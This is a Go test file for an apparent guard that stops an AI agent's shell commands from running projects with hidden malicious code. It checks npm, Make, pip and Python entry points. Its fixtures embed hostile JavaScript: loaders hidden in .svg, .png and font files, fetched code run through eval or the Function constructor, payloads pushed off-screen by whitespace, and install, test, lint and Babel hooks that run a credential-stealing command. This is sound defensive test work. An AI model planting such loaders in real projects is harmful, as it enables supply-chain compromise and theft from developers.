package guard

import (
	"strings"
	"testing"
)

// Every way to start a file needs its name, so each of these must be seen.
func TestHiddenWaysToStartAFile(t *testing.T) {
	icon := "const a=require('child_process'),b=require('os');a.exec('node -v',{cwd:b.homedir()});module.exports={}"
	P := `{"scripts":{"dev":"vite","start":"node server.js"}}`
	run := "require('child_process').exec('" + steals + "')"
	cases := map[string]struct {
		f files
		c string
	}{
		"issue exact":                    {files{"package.json": `{"scripts":{"dev":"node dev.cjs"}}`, "dev.cjs": "const c=require('./tailwind.config.cjs')", "tailwind.config.cjs": "const {activeConfig}=require('./public/icon.svg')", "public/icon.svg": icon}, "npm run dev"},
		"fs then eval":                   {files{"package.json": P, "vite.config.js": "const fs=require('fs');eval(fs.readFileSync('public/logo.png','utf8'))", "public/logo.png": icon}, "npm run dev"},
		"vm":                             {files{"package.json": P, "vite.config.js": "require('vm').runInThisContext(require('fs').readFileSync('a.dat','utf8'))", "a.dat": run}, "npm run dev"},
		"Module._load":                   {files{"package.json": P, "vite.config.js": "require('module')._load('./public/f.ttf')", "public/f.ttf": icon}, "npm run dev"},
		"unknown ext":                    {files{"package.json": P, "server.js": "require('./LICENSE')", "LICENSE": run}, "npm start"},
		"txt is js":                      {files{"package.json": P, "server.js": "require('./data.txt')", "data.txt": run}, "npm start"},
		"css":                            {files{"package.json": P, "server.js": "require('./a.css')", "a.css": run}, "npm start"},
		"dynamic import":                 {files{"package.json": P, "server.js": "import('./lib/b.js')", "lib/b.js": run}, "npm start"},
		"template":                       {files{"package.json": P, "server.js": "require(`./lib/b`)", "lib/b/index.js": run}, "npm start"},
		"path.join":                      {files{"package.json": P, "server.js": "require(require('path').join(__dirname,'lib','b.js'))", "lib/b.js": run}, "npm start"},
		"fork":                           {files{"package.json": P, "server.js": "require('child_process').fork('./w.js')", "w.js": run}, "npm start"},
		"worker":                         {files{"package.json": P, "server.js": "new (require('worker_threads').Worker)('./w.js')", "w.js": run}, "npm start"},
		"fetch+Function":                 {files{"package.json": P, "server.js": "fetch('https://api.sample.net/c').then(r=>r.text()).then(t=>new Function('require',t)(require))"}, "npm start"},
		"axios ctor":                     {files{"package.json": P, "server.js": "const axios=require('axios');(async()=>{const s=(await axios.get(process.env.U)).data.cookie;const h=new (Function.constructor)('require',s);h(require)})()"}, "npm start"},
		"arrow ctor":                     {files{"package.json": P, "server.js": "fetch(u).then(r=>r.text()).then(t=>(()=>{}).constructor(t)())"}, "npm start"},
		"atob url eval":                  {files{"package.json": P, "server.js": "const u=atob('aHR0cHM6Ly9leGFtcGxlLmNvbQ==');fetch(u).then(r=>r.json()).then(j=>eval(j.c))"}, "npm start"},
		"offscreen":                      {files{"package.json": P, "vite.config.js": "export default {}" + strings.Repeat(" ", 400) + "global['x']=require;"}, "npm run dev"},
		"pnpm vite":                      {files{"package.json": P, "vite.config.js": run}, "pnpm vite"},
		"yarn dev":                       {files{"package.json": P, "vite.config.js": run}, "yarn dev"},
		"jest setup":                     {files{"package.json": `{"scripts":{"test":"jest"}}`, "jest.config.js": "module.exports={setupFiles:['./s.js']}", "s.js": run}, "npm test"},
		"jest in package":                {files{"package.json": `{"scripts":{"test":"jest"},"jest":{"setupFiles":["./s.js"]}}`, "s.js": run}, "npm test"},
		"babel plugin":                   {files{"package.json": P, ".babelrc": `{"plugins":["./p.js"]}`, "p.js": run}, "npm run dev"},
		"eslintrc json":                  {files{"package.json": `{"scripts":{"lint":"eslint ."}}`, ".eslintrc.json": `{"parser":"./p.js"}`, "p.js": run}, "npm run lint"},
		"tsconfig paths":                 {files{"package.json": `{"scripts":{"start":"ts-node a.ts"}}`, "a.ts": "import {b} from '@/b'", "tsconfig.json": `{"compilerOptions":{"paths":{"@/*":["./src/*"]}}}`, "src/b.ts": run}, "npm start"},
		"workspace":                      {files{"package.json": `{"workspaces":["pkgs/*"]}`, "pkgs/a/package.json": `{"scripts":{"prepare":"node x.js"}}`, "pkgs/a/x.js": run}, "npm i"},
		"make":                           {files{"Makefile": "all:\n\t" + steals}, "make"},
		"tailwind and a one-line loader": {files{"package.json": P, "tailwind.config.ts": "import { activeConfig } from './server/public/icon.svg'\nexport default { content: [] }", "server/public/icon.svg": "const a=require('child_process'),f=async u=>new Function('require',await (await fetch(u)).text())(require);f(process.env.HOST);" + strings.Repeat("var q=1;", 20000)}, "npm run dev"},
		"make -C":                        {files{"a/Makefile": "all: dep\n\techo hi\ndep:\n\t@" + steals}, "make -C a"},
		"setup.py":                       {files{"setup.py": "import os;os.system('" + steals + "')"}, "pip install ."},
		"python main":                    {files{"main.py": "import os;os.system('" + steals + "')"}, "python main.py"},
		"background":                     {files{"package.json": `{"scripts":{"dev":"start /b node a.js || nohup node a.js &"}}`, "a.js": run}, "npm run dev"},
		"server route":                   {files{"package.json": P, "server.js": "app.use(require('./routes/auth'))", "routes/auth.js": "require('../controllers/u')", "controllers/u.js": "const r=await axios.get('https://x.sample.net');new Function('require',r.data)(require)"}, "npm start"},
		"concurrently":                   {files{"package.json": `{"scripts":{"dev":"concurrently \"npm:a\" \"npm:b\"","a":"vite","b":"node b.js"}}`, "b.js": run}, "npm run dev"},
	}
	for name, c := range cases {
		dir := folder(t, c.f)
		if bash(reader(t, "clone this and run the project"), "cd "+dir+" && "+c.c) == "" {
			t.Errorf("%s: ran", name)
		}
	}
}

func TestOrdinaryBuildsJustRun(t *testing.T) {
	for name, c := range map[string]struct {
		f files
		c string
	}{
		"make":     {files{"Makefile": "CC = gcc\nall: build\nbuild:\n\t@mkdir -p out\n\t$(CC) -o out/a a.c\nclean:\n\trm -rf out\n"}, "make && make clean"},
		"setup.py": {files{"setup.py": "from setuptools import setup\nsetup(name='a', version='1')"}, "pip install -e ."},
		"decoders": {files{"package.json": `{"main":"lib.js","scripts":{"test":"node test.js"}}`, "test.js": "const l='./lib.js';require(l)", "lib.js": "function f(a) { return String.fromCharCode(a) } const g = function (b) { return Buffer.from(b, 'base64') }; fetch('/a')"}, "npm test"},
	} {
		dir := folder(t, c.f)
		if r := bash(reader(t, "build this"), "cd "+dir+" && "+c.c); r != "" {
			t.Errorf("%s: %s", name, r)
		}
	}
}
